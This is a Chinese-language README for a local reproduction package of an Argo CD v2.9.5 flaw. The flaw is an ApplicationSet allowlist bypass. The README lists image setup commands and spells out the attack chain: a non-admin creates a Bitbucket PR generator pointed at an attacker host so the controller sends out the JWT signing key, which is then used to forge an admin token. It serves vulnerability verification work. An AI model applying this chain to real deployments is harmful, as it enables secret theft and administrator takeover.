# Argo CD 2.9.5 —— 复现镜像 + CVE-2026-159580 复现交付

本目录是交付根目录：一个 **Argo CD v2.9.5**（`argocd-server` +
`argocd-applicationset-controller` + 内存版 Kubernetes API 替身）复现镜像（`role=repro`，单容器），
以及 CVE-2026-159580（CWE-863：`argocd-applicationset-controller` 的 `--allowed-scm-providers`
白名单未覆盖 Bitbucket Cloud / Azure DevOps 的 Pull Request 生成器；有 ApplicationSet 管理权限的
非管理员用户可以把生成器的 `api` 指向攻击者主机、`tokenRef` 指向 `argocd-secret`，控制器于是把
`server.secretkey` 作为 Bearer token 发到攻击者主机；攻击者用该密钥铸造 `admin:login` 会话 JWT，
从而获得管理员能力）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定、瘦身审计）
- 漏洞报告：`REPORT-CVE-2026-159580.md`
- PoC：`poc/cve-2026-159580.py`；证据：`evidence/CVE-2026-159580.pcap`、`evidence/SHA256SUMS`、
  `evidence/MAP.tsv`
- 状态表：见文末 STATUS 区块

## 镜像

- 交付镜像 tag：`argocd:2.9.5`；digest：
  `sha256:ee676b0e0a649ed38c3c0da26bdc38e2133678a598718178279c927565cc14cf`
  （`docker image inspect argocd:2.9.5 --format '{{.Id}}'` 应一致）
- 上游：官方 `quay.io/argoproj/argocd:v2.9.5`（v2.9.5，commit `f9436641a616d277ab1f98694e5ce4c986d4ea05`，
  单一复用的 `argocd` 二进制，各组件以 symlink 启动；镜像内另有 helm / kustomize / 各 controller /
  dex / notifications / UI 资源）。
- 交付 tar：放在**交付目录之外**的外部 tar 目录（本机为 `/home/wsl/chat/docker_tar/argocd_2.9.5.tar`，
  同一 inode 另以硬链接出现在默认 sibling `/home/wsl/chat/argocd_2.9.5_artifacts/argocd_2.9.5.tar`，
  两处 sha256/字节数一致）；**以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准**（交付目录内
  不含任何 `*.tar`）。tar sha256 `393edbfa247119487a7761ae3ac253bccf0a279cbc2518c56f248f710e04f6fe`，
  213,396,992 字节。门禁：
  `clean-delivery.sh <项目根> --tar-dir /home/wsl/chat/docker_tar`（或默认 sibling）。
- 构建：`quay.io/argoproj/argocd:v2.9.5` 的 `argocd` 二进制 → `strip --strip-unneeded` →
  放进 `debian:bookworm-slim`（仅 `ca-certificates tini`，`--no-install-recommends`，清理 apt
  缓存/docs/man/locale）；去掉 helm、kustomize、repo-server、dex、notifications、UI 静态资源、
  git/gpg wrapper（本 CVE 链路不需要）。镜像内另有静态 Go 小工具 `fake-k8s`（6.7MB，进程内内存版
  Kubernetes API，仅监听容器内 `127.0.0.1:6443`，支持 ConfigMaps/Secrets/Namespaces/Events/
  Applications/AppProjects/ApplicationSets 的 list/watch/get/create/update/patch/delete）与
  `seed.json` 预置状态。构建文件（Dockerfile、entrypoint、seed.json、fake-k8s 源码）已归档到兄弟
  目录 `argocd_2.9.5_build/`。
- 瘦身审计（详见 `MANIFEST.json` 的 `image.slimming`）：
  - `profile=repro-rebuild`；`before_bytes=437575808`（官方 v2.9.5 镜像）→
    `after_bytes=209940432`（本交付镜像）
  - `methods`：multi-stage-build-from-official-argocd-v2.9.5、strip-argocd-multiplexed-binary、
    slim-base-debian-bookworm-slim-apt-no-install-recommends-cleanup、
    drop-unused-argocd-suite-components-helm-kustomize-git-gpg-dex-notifications-ui、
    minimal-in-memory-k8s-api-helper
  - 瘦身后重新跑过本镜像上的完整 PoC 验证（`verified_digest` 即本镜像 digest）

## 导入镜像

```bash
# 在外部 tar 目录内（例如 /home/wsl/chat/docker_tar/ 或你放置 tar 的目录）
sha256sum argocd_2.9.5.tar    # 与 MANIFEST.json 的 tar_sha256 / tar_bytes 对照
docker load -i argocd_2.9.5.tar
docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^argocd:2\.9\.5$'
docker image inspect argocd:2.9.5 --format '{{.Id}}'   # 应为 sha256:ee676b0e...（见上）
```

## 启动

```bash
docker run -d --name argocd_159580 -p 127.0.0.1:18085:8080 argocd:2.9.5
# 等就绪（约 6-10 秒）
for i in $(seq 1 30); do docker logs argocd_159580 2>&1 | grep -q 'serving on port 8080' && break; sleep 1; done
docker logs argocd_159580 2>&1 | grep -E 'ApplicationSet Controller is starting|Starting manager|serving on port 8080'
docker port argocd_159580             # 8080/tcp -> 127.0.0.1:18085
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  -X POST 'http://127.0.0.1:18085/api/v1/session' -H 'Content-Type: application/json' \
  -d '{"username":"attacker","password":"repro-attacker-pass"}'   # 200
```

- 容器内对外只监听 `8080/tcp`（argocd-server API，`--insecure` 明文 HTTP）；`argocd-applicationset-controller`
  （metrics/probe/webhook 均在 `127.0.0.1`）与 `fake-k8s`（`127.0.0.1:6443`）只在容器内回环，不发布到宿主。
- 如果改用 `-P` 随机端口（或 `run-app.sh`），**每次重建端口都不同**，必须用 `docker port <容器名>`
  现查；PoC 给 `--target http://127.0.0.1:<现查端口>` 即可（PoC 会按端口映射自动找到容器并取
  Docker bridge 网关 IP；也可 `--attacker-ip` 显式指定）。
- 预置状态（`seed.json`，均写入 fake-k8s 的内存存储）：
  - `argocd-cm`：`url: http://127.0.0.1:8080`、`accounts.attacker: login`、
    `accounts.attacker.enabled: "true"`（不设置 `admin.enabled`，admin 账号保持默认启用）
  - `argocd-rbac-cm`：`policy.default: ""`（默认拒绝）、
    `policy.csv`：`p, role:appset-manager, applicationsets, create|get|list|update, default/*, allow`、
    `g, attacker, role:appset-manager`（attacker **没有** `applications, get`）
  - `argocd-secret`：`server.secretkey`（JWT 签名密钥，复现专用，明文
    `repro-only-jwt-signing-key-for-cve-2026-159580-001`）、attacker 的 bcrypt 口令哈希
    （预置口令 `repro-attacker-pass`，仅本地复现用）
  - `AppProject default`（destinations/sourceRepos 全开）
  - Application `finance-app`、`restricted-app`（对照：attacker token 看不到，伪造 admin token 能看到）
- **控制器启动参数包含本 CVE 的前提加固项**：`argocd-applicationset-controller
  --allowed-scm-providers https://github.com`（白名单只允许 GitHub 的自定义 API URL）。
- 安全声明：镜像带弱预置口令（`attacker` / `repro-attacker-pass`）与已知 JWT 签名密钥，
  **仅供本地复现**；请只绑定 `127.0.0.1`，严禁暴露到公网或不可信网络。用完删除容器：
  `docker rm -f argocd_159580`。

## 一键验证

```bash
# 在项目目录内（交付根目录）
bash /path/to/vul/kit/scripts/repro-verify.sh poc/cve-2026-159580.py \
    --target http://127.0.0.1:18085 --cve CVE-2026-159580 \
    --capture-filter "tcp port 18085 or tcp port 19000" \
    --update-manifest --timeout 180 --force
# 末行：REPRO_VERIFY: PASS

# 或者手工（nonce 自定）
REPRO_NONCE=RV-manual01 python3 poc/cve-2026-159580.py --target http://127.0.0.1:18085
# 末行：REPRO_VERDICT: PASS ...
```

抓包需要同时覆盖两类流量：宿主发布端口（API 调用，默认 18085）与容器到宿主 Docker bridge
（`172.17.0.1:19000`，攻击者 SCM 监听，PoC 自己启动）。PoC 默认在宿主 `172.17.0.1:19000` 起一个
“攻击者 SCM 主机”HTTP 监听；若 19000 被占用可用 `--attacker-port` 换端口并同步改
`--capture-filter`。

PoC 共发 7 次 API 请求 + 接收 2 次控制器外泄请求：
1. 对照-0 无 token `GET /api/v1/applications` → 401
2. `POST /api/v1/session`（attacker / 预置口令）→ 200 + JWT
3. 对照-1 attacker token `GET /api/v1/applications` → 200 但 `items: null`（RBAC 过滤）
4. 对照-2 创建 `gh-ctl-<nonce>`（`pullRequest.github.api=http://172.17.0.1:19000`，
   `tokenRef=argocd-secret/server.secretkey`）→ 控制器报
   `scm provider not allowed: http://172.17.0.1:19000`，攻击者主机 0 命中
5. 触发 创建 `bb-atk-<nonce>`（`pullRequest.bitbucket.api=http://172.17.0.1:19000`、
   `repo=<nonce>-repo`、`bearerToken.tokenRef=argocd-secret/server.secretkey`）→ 控制器
   `GET /repositories/attacker/<nonce>-repo/pullrequests/` 带着
   `Authorization: Bearer <server.secretkey>` 打到攻击者主机（secret 外泄），
   且 `ParametersGenerated=True`
6. 触发-2 用泄漏的 `server.secretkey` 伪造 `admin:login` HS256 JWT → `GET /api/v1/applications`
   返回 200，看到 `finance-app`、`restricted-app`、`pr-7-leak-pr`

## 已知现象（不是坏了）

- **Redis 告警**：本镜像不含 Redis；`argocd-server` 会周期性打印
  `Failed to resync revoked tokens ... argocd-redis ... no such host`。不影响 API 与
  JWT 校验（对照请求均 200/401 正常），也不会阻止伪造 token（`jti` 为随机新值）。
- **控制器首次 reconcile 可能请求两次攻击者主机**（创建事件 + 状态更新后的重新 reconcile），
  抓包里会看到两条相同的 `/repositories/attacker/<nonce>-repo/pullrequests/` 请求（帧 68 与 95），
  属正常。
- **appset 创建 API 的 HTTP body 直接是 ApplicationSet JSON 对象**（不是 `{"applicationset": ...}`
  包装），由 gRPC-gateway 的 `body` 映射决定；`upsert` 是 query 参数。
- 重复用手工 nonce 在同一容器里跑，会多出不同的 appset/application（名称带 nonce）；要干净状态就
  `docker rm -f argocd_159580` 后重新 run。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-159580 | PASS | 124 | evidence/CVE-2026-159580.pcap | poc/cve-2026-159580.py | REPORT-CVE-2026-159580.md | Argo CD v2.9.5 (--allowed-scm-providers https://github.com): non-admin attacker created ApplicationSet bb-atk-rv-d267b0bfb45741c8a2efa41e with Bitbucket Cloud PR generator api=http://172.17.0.1:19000; controller bypassed allowlist and GET /repositories/attacker/rv-d267b0bfb45741c8a2efa41e-repo/pullrequests/ sent Authorization: Bearer <argocd-secret server.secretkey> to attacker host (match=True); leaked key forged admin:login JWT listing ('finance-app', 'restricted-app'); controls: GitHub PR generator refused ('scm provider not allowed'), no-token 401, attacker token cannot see finance-app/restricted-app; nonce=RV-d267b0bfb45741c8a2efa41e |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
